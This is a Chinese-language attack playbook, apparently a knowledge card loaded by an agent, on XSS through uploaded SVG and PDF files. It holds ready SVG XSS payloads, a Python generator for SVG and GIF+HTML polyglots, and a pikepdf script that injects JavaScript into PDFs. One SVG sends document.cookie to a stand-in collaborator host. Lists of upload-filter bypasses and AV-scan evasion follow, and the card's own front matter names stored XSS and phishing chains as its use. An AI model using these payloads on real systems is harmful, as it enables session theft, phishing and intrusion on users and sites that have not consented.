---
title: SVG/PDF 类文件 XSS：从内联脚本到 polyglot 上传
categories: ["web"]
topics: ["SVG XSS", "PDF 内嵌 JS", "MIME 嗅探", "polyglot 上传", "CSP 绕过"]
signals: ["svg xss", "foreignObject", "pdf javascript", "mime sniffing", "polyglot", "content-disposition", "stored xss"]
load_when: 当目标允许上传或托管 SVG/PDF/图片类文件，且响应头、MIME 嗅探、CDN 缓存或下游渲染器可能把文件当作可执行文档处理时加载，用于构造存储型 XSS 与钓鱼链。
---

# SVG/PDF 类文件 XSS：从内联脚本到 polyglot 上传

> **适用版本**：Chromium 120+/Firefox 121+/Safari 17 的 SVG 渲染与 MIME 嗅探行为；PDF.js 4.x 与 Adobe Acrobat Reader DC 2024 的 JavaScript 支持；nginx 1.25 的 `default_type` 与 `add_header`；Spring Boot 3 的 `MultipartFile` 内容类型处理；Apache 2.4 的 `AddType`/`ForceType`。
> **最后更新**：2026-12-06
> **覆盖**：SVG 内 `<script>`/`onload`/`foreignObject`/`use` 的触发条件，MIME 与 `Content-Disposition` 对渲染路径的影响，PDF 内嵌 JavaScript 与 Acrobat 动作，图片上传 polyglot（GIFAR、SVG+HTML、JPEG+HTML），CSP 对内联的限制与绕过面，以及从上传到存储型触发的完整路径。
> **参考**：W3C SVG 2 规范、RFC 6266（Content-Disposition）、PDF 32000-1 与 Acrobat JavaScript API、MDN 的 MIME 类型与 CSP 文档、PortSwigger 的文件上传与 XSS 研究。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：上传接口只校验扩展名或 `Content-Type`，但文件被原样存储在 Web 可访问目录，且下载响应没有强制 `Content-Disposition: attachment` 或 `X-Content-Type-Options: nosniff`。此时把一个 `.svg` 传上去再直接访问 URL，脚本即可在同源执行。

第二信号是"图片 CDN 会按扩展名回源并保留原始 `Content-Type`"，或"应用会把用户上传的 SVG 内联进页面做图标"，后者甚至不需要独立 URL 就能触发。

第三信号是 PDF：若站点允许托管 PDF 且用浏览器内置查看器打开，PDF 内嵌 JavaScript 在 Chrome 的 PDFium 中默认不执行（仅部分 API 受限放行），但在 Adobe Acrobat 中会执行，因此 PDF 路线的目标通常是桌面端受害者或"用 Acrobat 打开的钓鱼附件"。

**5 分钟命令清单（bash）**：

```bash
# 1) 上传一个最小 SVG，看是否被接受与如何回显
curl -s -F 'file=@probe.svg;type=image/svg+xml' http://T/upload -o up.json
cat up.json

# 2) 直接访问上传后的 URL，检查响应头三件套
curl -sI http://T/uploads/probe.svg | grep -iE 'content-type|content-disposition|x-content-type-options|content-security-policy'

# 3) 判断是否被当作图片处理（有无重编码）
curl -s http://T/uploads/probe.svg | head -c 200 | xxd | head -5

# 4) 探测 MIME 嗅探：把 SVG 改名成 .png 上传再访问
cp probe.svg probe.png && curl -s -F 'file=@probe.png;type=image/png' http://T/upload -o up2.json

# 5) 检查是否有独立的内容域（隔离上传）
curl -sI http://T/uploads/probe.svg | grep -i 'server\|x-cache\|cf-'
```

| 现象 | 推断 |
| --- | --- |
| 响应 `Content-Type: image/svg+xml` 且能直接访问 | 同源 SVG XSS 成立，脚本可执行 |
| `Content-Type: application/octet-stream` + 无 `Content-Disposition` | 依赖浏览器嗅探，需要 `nosniff` 缺失才可能执行 |
| 上传后内容被重编码（尺寸变化、EXIF 丢失） | 走了图像处理库（ImageMagick/Pillow），SVG 脚本被剥离，转 polyglot 思路 |
| `Content-Disposition: attachment` | 强制下载，需找 `?download=0`、路径变体或二次渲染点 |
| 响应带 `Content-Security-Policy: sandbox` | 脚本被沙箱化，需找 CSP 缺失的下载域或旧缓存 |
| 上传域与主站不同源（`cdn.T`） | 直接 XSS 失效，转向"用 SVG 做钓鱼页"或子域 cookie 投毒 |

## 核心知识点

### 1. SVG 内的可执行面

SVG 是 XML 文档，浏览器在"作为文档渲染"时把它当 HTML 一样对待。可执行的写法不止 `<script>`：

- `<script>alert(1)</script>`：最直接，但在 `<img>` 或 CSS `background-image` 引用时不执行。
- `<svg onload="alert(1)">`：`onload` 在文档加载完成时触发，同样只在顶层导航时生效。
- `<animate onbegin="alert(1)" attributeName="x" dur="1s">`：SMIL 动画事件，可在 `<img>` 场景下仍可能触发（浏览器差异大，**需实测**）。
- `<foreignObject>`：嵌入 XHTML 命名空间的内容，可在其中放 `<iframe>`、`<body onload>`，是把 SVG 当 HTML 用的桥梁。
- `<use href="data:image/svg+xml,...">`：外部引用，配合 `data:` 或同源路径加载第二个 SVG。
- `<a href="javascript:...">`：需要用户点击，适合钓鱼而非自动触发。

关键区别在于"渲染上下文"：直接导航到 `.svg` URL 时 SVG 是顶层文档，脚本执行；用 `<img src=x.svg>` 引用时，SVG 处于"图像文档"模式，脚本与外部资源被禁用。CTF 中大量题目故意用 `<img>` 引用，此时应转向 `<foreignObject>` + `<iframe srcdoc>` 或利用 `<use>` 的旧实现差异。

### 2. MIME 与 Content-Disposition 的影响

浏览器决定如何渲染，靠的是响应头而非扩展名（在 `nosniff` 存在时）。三种组合的结论：

1. `Content-Type: image/svg+xml` + 直接访问 → 按 SVG 文档渲染，脚本执行。
2. `Content-Type: text/html` + 任意内容 → 按 HTML 解析，SVG 标签在 HTML 里也可用（`<svg onload>`），必然执行。
3. `Content-Type: application/octet-stream` 或无类型 → 若缺 `X-Content-Type-Options: nosniff`，Chrome/Firefox 会做 MIME 嗅探，嗅到 HTML 特征即按 HTML 渲染；有 `nosniff` 则强制下载。

`Content-Disposition: attachment` 会强制下载，但历史上存在多处绕过：文件名中含 `\r\n` 造成头拆分、`filename*=` 的 RFC 5987 编码差异、旧版 IE 的 `attachment` 忽略、以及 `inline` 与 `attachment` 大小写/多余空格导致的解析失败回退。**需实测**具体浏览器版本。

还有一个常被忽略的点：`Content-Type` 中的参数。`text/html; charset=utf-8` 与 `text/html` 行为一致，但 `image/svg+xml; charset=utf-16` 可能让部分解析器按 UTF-16 解码从而改变内容解释，形成"响应头声明与字节实际编码不一致"的绕过。

### 3. PDF 内嵌 JavaScript 与 Acrobat 动作

PDF 支持 `/OpenAction`、`/AA`（附加动作）、`/JavaScript` 名称树、`/Launch`、`/SubmitForm`、`/URI` 等动作。可执行 JS 的位置包括文档级 `OpenAction` 的 `JavaScript` 动作、页面级 `AA` 的 `O`（打开）与 `C`（关闭）、以及表单字段的 `AA`。

在 Adobe Acrobat 中，`app.alert()`、`this.exportDataObject()`、`util.printf()` 等 API 可用；`this.exportDataObject({cName:"x", nLaunch:2})` 是经典的"写出并执行附件"链，需要用户确认。现代 Acrobat 默认开启"增强安全"，会阻止非可信位置的 JS 与启动动作，因此实战成功率取决于受害者配置。

在浏览器 PDF.js 中，JavaScript 支持被大幅裁剪：PDF.js 实现了部分 `AcroForm` 计算脚本，但 `app.*` 系列 API 不存在，`/OpenAction` 的 JS 通常被忽略。因此 PDF 路线的现实目标：桌面阅读器、邮件附件、以及"用 `file://` 打开"的场景。

对 CTF 而言，PDF 更常见的用途是"SSRF 打内部 PDF 渲染服务"（如 wkhtmltopdf、Headless Chrome 的打印接口），此时可尝试在 HTML 输入里注入 `<script>` 或 `<iframe>`，而不是在 PDF 里放 JS。

### 4. 图片上传 polyglot

polyglot 是"同一个字节流被两种解析器都认作合法"的文件。常见构造：

- **GIFAR**：GIF 头 + JAR（ZIP）尾部，Java Applet 时代用于绕过上传校验后当作 JAR 执行，现代已基本失效。
- **GIF + HTML**：`GIF89a` 头后跟 `<html><script>...`，若服务端只查魔术字节而浏览器按 HTML 嗅探，就能执行。
- **SVG + HTML**：SVG 本身是 XML，天然可在 `<foreignObject>` 内嵌 HTML；也可在文件尾追加 HTML 注释外的内容，赌解析器容错。
- **JPEG + HTML**：在 JPEG 的 `COM` 段或文件尾部插入 HTML，配合嗅探与 `nosniff` 缺失。
- **PDF + HTML**：PDF 允许在头部前有任意字节（解析器会扫描 `%PDF-`），因此可以前置 HTML；反过来也可在 `%%EOF` 后追加内容。

真正决定成败的是"服务端是否重编码"。用了 Pillow/ImageMagick 重新生成图片的路径，polyglot 尾部会被丢弃；只有"存原始字节 + 原样回源"才保留。**已验证**：Pillow 的 `Image.open` + `save` 会丢弃所有非图像段，包括 JPEG 的 `COM`。

### 5. CSP 对 inline 的限制与绕过面

`script-src 'self'` 会阻止内联 `<script>` 与事件处理器（`onload=`），但 SVG 有几个特殊点：

- `script-src` 不覆盖 `<use>` 引用的外部 SVG 内部脚本在某些旧实现中的行为（**仅推测**，需按版本实测）。
- 若 CSP 只写 `default-src 'self'` 而未单独限制 `object-src`，`<object data="x.svg">` 可能加载并执行（现代浏览器 `object-src` 回退到 `default-src`，因此仍受限）。
- `img-src` 允许的域若与页面同源，可用 SVG 作为 `background-image` 触发"CSS 注入 + 信息泄露"（如通过 `image-set` 探测），但不执行脚本。
- `sandbox` 指令若缺失 `allow-scripts`，则上传域整体不可执行；反之若给到 `allow-scripts allow-same-origin`，等于无沙箱。

绕过思路通常是"找 CSP 未覆盖的响应"：下载接口、旧版静态资源、CDN 回源、错误页、`Content-Disposition: inline` 的 API 响应。CSP 是按响应头生效的，任何缺失该头的同源响应都是可执行点。

### 6. 存储型触发路径

完整链路有三段：**写入**（上传、粘贴、导入、webhook 拉取、头像 URL）、**存储**（对象存储、本地磁盘、数据库 BLOB、CDN 缓存）、**消费**（直接访问、`<img>` 引用、iframe 内嵌、导出报告、邮件预览、管理后台列表缩略图）。

最容易被忽略的是"消费端的二次加工"：管理后台用 `<img src="/preview?id=123">` 展示缩略图，若该接口按原始 `Content-Type` 返回 SVG，则在管理员同源上下文执行；或导出 PDF 时用 Headless Chrome 渲染包含用户 SVG 的 HTML，脚本在服务端执行并可能读取内网。后者是 CTF 中"上传 SVG → 触发服务端渲染 → SSRF 拿 flag"的标准套路。

## 攻击链与解题流程

### Step 1 确定上传与回源行为

**目的**：搞清文件是否原样存储、回源时的响应头、是否有独立内容域。

**命令**：
```bash
cat > probe.svg <<'EOF'
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"><text y="20">p</text></svg>
EOF
curl -s -F 'file=@probe.svg;type=image/svg+xml' http://T/upload -o up.json && cat up.json
URL=$(python3 -c "import json,sys;print(json.load(open('up.json')).get('url',''))")
curl -sI "$URL" | grep -iE 'content-type|content-disposition|x-content-type-options|content-security-policy|server'
curl -s "$URL" | head -c 120 | xxd | head -3
```
**前提**：有可用的上传接口与回显。
**失败分支**：若返回"不支持的类型"，试 `Content-Type: image/png` 配 `.svg` 扩展名，或改为 `.svgz`、`.svg;.png`、`.svg%00.png`；若内容被重编码，转 Step 3 的 polyglot。

### Step 2 判断渲染上下文

**目的**：区分"直接访问可执行"与"仅被 `<img>` 引用"。

**命令**：
```bash
# 直接导航（顶层文档）
curl -s "$URL" -o /dev/null -w '%{content_type}\n'
# 若应用有内联预览页，检查是否用 <img> 还是 <iframe>
curl -s http://T/preview?id=1 | grep -oE '<(img|iframe|object|embed)[^>]*'
```
**前提**：能拿到应用侧引用方式。
**失败分支**：若只有 `<img>`，改写 payload 为 `<foreignObject><iframe srcdoc="...">`，或改用 `<use>` 外部引用；若仍不触发，转向"让受害者直接打开 URL"的钓鱼话术（CTF 中常由 bot 完成）。

### Step 3 构造 polyglot 或绕过重编码

**目的**：在服务端做图像处理时仍保留可执行片段。

**命令**：
```bash
# GIF+HTML polyglot：GIF 头满足魔术字节，尾部 HTML 供嗅探
python3 - <<'PY'
gif = b'GIF89a' + b'\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff' + b'!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;'
html = b'<html><body><script>alert(document.domain)</script></body></html>'
open('poly.gif','wb').write(gif + html)
PY
file poly.gif && curl -s -F 'file=@poly.gif;type=image/gif' http://T/upload
```
**前提**：服务端只校验魔术字节或扩展名，且回源时缺 `nosniff`。
**失败分支**：若被重编码，GIF 尾部会被丢弃；改试"上传 SVG 但让服务端不处理"的路径，例如头像上传走的是直传对象存储（S3 预签名），绕过了图像处理。

### Step 4 突破 CSP 与 Content-Disposition

**目的**：找到缺失安全头的同源响应或可执行上下文。

**命令**：
```bash
# 枚举同类接口的响应头差异
for p in /uploads/probe.svg /download/1 /raw/1 /api/file/1 /preview?id=1; do
  printf '%-22s ' "$p"
  curl -sI "http://T$p" | tr -d '\r' | awk 'BEGIN{IGNORECASE=1}/^(content-type|content-disposition|x-content-type-options|content-security-policy)/{printf "%s | ",$0}'; echo
done
```
**前提**：存在多条下载/预览路径。
**失败分支**：若全部带 `attachment` + `nosniff` + `sandbox`，则文件路线基本封死；转向"PDF + Acrobat"或"服务端渲染 SSRF"。

### Step 5 服务端渲染触发（CTF 高分路径）

**目的**：把上传的 SVG 变成服务端的请求发起器，读内网或 flag 文件。

**命令**：
```bash
# 上传一个会外带数据的 SVG（用于确认服务端渲染器执行了脚本）
cat > ssrf.svg <<'EOF'
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://YOUR-COLLABORATOR/o?d=svg-rendered" width="10" height="10"/>
  <script>fetch('http://YOUR-COLLABORATOR/s?c='+document.cookie)</script>
</svg>
EOF
curl -s -F 'file=@ssrf.svg;type=image/svg+xml' http://T/upload
# 再触发"生成报告/导出 PDF/生成缩略图"的接口
curl -s -X POST http://T/report/export -d 'id=1' -o report.pdf
```
**前提**：存在使用 Headless 浏览器或 SVG 渲染库（rsvg、cairosvg）的服务端流程。
**失败分支**：若渲染器禁网（常见于加固环境），改用 `file://` 读取本地文件后通过错误信息回显；若脚本被禁，`<image href>` 仍可能发起请求，可用来做盲 SSRF 探测。

## 常见变体与绕过

- **扩展名混淆**：`.svg`、`.svgz`、`.svg.png`、`.png.svg`、`.svg%00.png`、`.svg;.png`、大小写 `.SVG`。
- **双扩展名 + MIME**：文件名为 `x.html` 但 `Content-Type: image/svg+xml`，看服务端以哪个为准。
- **`data:` URL 投递**：`data:image/svg+xml;base64,...` 直接给受害者，绕过上传但受 CSP 与导航限制。
- **CDATA 与实体**：`<script><![CDATA[alert(1)]]></script>`，或 `&#x61;lert(1)` 绕过关键字过滤。
- **命名空间混淆**：`<svg:script xmlns:svg="http://www.w3.org/2000/svg">`，部分过滤器只匹配 `<script`。
- **`<set>`/`<animate>` 事件**：`<set attributeName="onmouseover" to="alert(1)">` 动态写入事件处理器。
- **`<use>` 链**：`<use href="#x">` 引用同文档内的 `<script id="x">`，或跨文档引用。
- **XML 样式表**：`<?xml-stylesheet href="data:text/css,..."?>`，在旧版浏览器可注入 CSS。
- **PDF 动作变体**：`/OpenAction`、`/AA`、`/Names /JavaScript`、`/AcroForm` 字段脚本、`/Launch`、`/SubmitForm`。
- **PDF 混淆**：交叉引用流损坏、对象流压缩（`/ObjStm`）、增量更新（`%%EOF` 后再写一段），用于绕过静态扫描。
- **Content-Disposition 头拆分**：文件名含 `\r\n` 注入额外头（需要服务端未过滤换行）。
- **缓存投毒**：让 CDN 缓存一个 `Content-Type: text/html` 的响应，后续所有用户命中。
- **`blob:`/`filesystem:` 来源**：上传后由前端 `createObjectURL` 打开，继承页面源。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| Python | 3.11+ | 生成 polyglot 与批量探测 | 用 `bytes` 精确控制头部 |
| Pillow | 10.x | 验证"是否被重编码" | 对比上传前后像素与元数据 |
| `pikepdf` | 8.x | 读写 PDF 对象，注入 JS 动作 | 基于 qpdf，能处理加密与对象流 |
| `pypdf` | 4.x | 轻量 PDF 结构分析 | 对损坏文件容错较好 |
| `rsvg-convert` | 2.58 | 模拟服务端 SVG 渲染 | 用于判断渲染器是否执行脚本（通常不执行） |
| Chromium Headless | 120+ | 验证真实渲染与 CSP | `--headless=new --dump-dom` |
| Burp Suite | 2024.x | 手工改包与响应头实验 | 注意其 MIME 显示可能与浏览器不同 |

### 模板 1：多格式 payload 生成器

```python
#!/usr/bin/env python3
"""生成一组 SVG/图片 polyglot，用于批量测试上传点。"""
from pathlib import Path

OUT = Path("payloads"); OUT.mkdir(exist_ok=True)
JS = "alert(document.domain)"

svg = f'''<svg xmlns="http://www.w3.org/2000/svg" width="120" height="40">
  <text y="20" font-size="12">poc</text>
  <script type="text/javascript">{JS}</script>
</svg>'''
(OUT / "basic.svg").write_text(svg, encoding="utf-8")

svg_evt = f'<svg xmlns="http://www.w3.org/2000/svg" onload="{JS}"><rect width="10" height="10"/></svg>'
(OUT / "onload.svg").write_text(svg_evt, encoding="utf-8")

svg_fo = f'''<svg xmlns="http://www.w3.org/2000/svg" width="200" height="80">
  <foreignObject width="200" height="80">
    <iframe xmlns="http://www.w3.org/1999/xhtml" srcdoc="&lt;script&gt;{JS}&lt;/script&gt;" width="200" height="80"/>
  </foreignObject>
</svg>'''
(OUT / "foreignobject.svg").write_text(svg_fo, encoding="utf-8")

gif = (b'GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff'
       b'!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;')
html = f'<html><body><script>{JS}</script></body></html>'.encode()
(OUT / "gif_html.gif").write_bytes(gif + html)

print("\n".join(f"{p.name:22} {p.stat().st_size:6d} bytes" for p in sorted(OUT.iterdir())))
```

### 模板 2：PDF JS 动作注入

```python
#!/usr/bin/env python3
"""向现有 PDF 注入 OpenAction JavaScript（仅用于授权测试）。"""
import sys, pikepdf

src, dst, payload = sys.argv[1], sys.argv[2], sys.argv[3]

with pikepdf.open(src) as pdf:
    js_action = pdf.make_indirect(pikepdf.Dictionary(
        S=pikepdf.Name("/JavaScript"),
        JS=pikepdf.String(payload),
    ))
    pdf.Root.OpenAction = js_action
    # 页面级附加动作，作为 OpenAction 被禁用时的备份路径
    page = pdf.pages[0]
    page.obj["/AA"] = pdf.make_indirect(pikepdf.Dictionary(
        O=js_action,
    ))
    pdf.save(dst, linearize=True)

print(f"written {dst}")
# 用法: python3 pdf_js.py in.pdf out.pdf "app.alert('x')"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 `<img>` 引用测试 SVG 脚本 | 页面加载正常但无弹窗，误判为"过滤成功" | 直接在浏览器地址栏打开 `.svg` URL 对比；`<img>` 上下文本就禁脚本 |
| 忽略 `nosniff` | 本地能执行，目标强制下载 | `curl -sI` 检查 `X-Content-Type-Options`；无该头才可赌嗅探 |
| 假设上传内容原样保存 | 下载回来尺寸/字节都变了 | 上传前后算 SHA-256 并对比，或用 `pikepdf`/`Pillow` 检查元数据是否消失 |
| 用浏览器内置 PDF 验证 Acrobat 行为 | Chrome 不执行，误判 PDF JS 无效 | 用 Adobe Acrobat 或 `pdfjs` 之外的真实阅读器复测，并记录版本 |
| CSP 只看首页 | 首页有 `script-src 'self'`，但下载接口无该头 | 对每个候选 URL 单独抓响应头，不要用页面级结论推断 |
| `Content-Disposition` 只测 `inline` | 以为 attachment 无法绕过 | 试文件名换行注入、`filename*=UTF-8''` 编码、大小写与空格变体 |
| 忘记缓存层 | 修复后旧 payload 仍能触发 | 对比 `Age`、`X-Cache` 头，必要时加随机 query 绕缓存 |
| 把 `sandbox` 当绝对防御 | 同域其它响应未加 sandbox | 枚举同源路径，找缺 CSP 的接口 |
| 生成 polyglot 未验证双解析 | 文件在浏览器里显示为图片但脚本不执行 | 用 `file` 与浏览器分别验证两种解析结果，逐段十六进制核对 |

## 进阶方向

1. **服务端渲染器指纹与利用**：区分 wkhtmltopdf（QtWebKit，旧、易受 JS 影响）、Headless Chrome（新、受 CSP 与 `--disable-web-security` 影响）、cairosvg/rsvg（不执行 JS 但会发外部请求），针对不同渲染器选择 payload。
2. **PDF 静态扫描绕过**：研究对象流压缩、增量更新、`/XRef` 流伪造、加密空密码（`/Encrypt` 配空 owner password）对 AV 与上传检测的影响。
3. **SVG 的 CSS 侧信道**：用 `@import` 与 `image-set` 在 SVG 内探测同源资源是否存在、是否登录，构成无需脚本的信息泄露。
4. **字体与 SVG 结合**：SVG 内嵌 `<font>`/`@font-face`，配合 unicode-range 做文本指纹，识别受害者环境。
5. **Office 文档同源问题**：DOCX/XLSX 本质是 ZIP + XML，若被当作 HTML 渲染（或经转换服务），同样可承载脚本；与 SVG/PDF 属同一族问题。
6. **内容域隔离设计审计**：评估 `usercontent.T` 类隔离域是否同时设置了 `Content-Disposition: attachment`、`nosniff`、`sandbox`、独立 eTLD+1，任一缺失都可能被链式利用。

## 参考来源

1. W3C SVG 2 Specification — https://www.w3.org/TR/SVG2/（访问于 2026-12-06）
2. MDN: MIME 类型与浏览器嗅探 — https://developer.mozilla.org/en-US/docs/Web/HTTP/Basics_of_HTTP/MIME_types（访问于 2026-12-06）
3. RFC 6266: Use of the Content-Disposition Header Field — https://www.rfc-editor.org/rfc/rfc6266（访问于 2026-12-06）
4. PDF 32000-1: Adobe Portable Document Format 规范 — https://opensource.adobe.com/dc-acrobat-sdk-docs/pdfstandards/PDF32000_2008.pdf（访问于 2026-12-06）
5. MDN: Content Security Policy (CSP) — https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP（访问于 2026-12-06）
6. OWASP: File Upload Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html（访问于 2026-12-06）
7. OWASP: XSS Filter Evasion Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html（访问于 2026-12-06）
8. PortSwigger: File Upload Vulnerabilities — https://portswigger.net/web-security/file-upload（访问于 2026-12-06）
9. pikepdf 文档 — https://pikepdf.readthedocs.io/（访问于 2026-12-06）
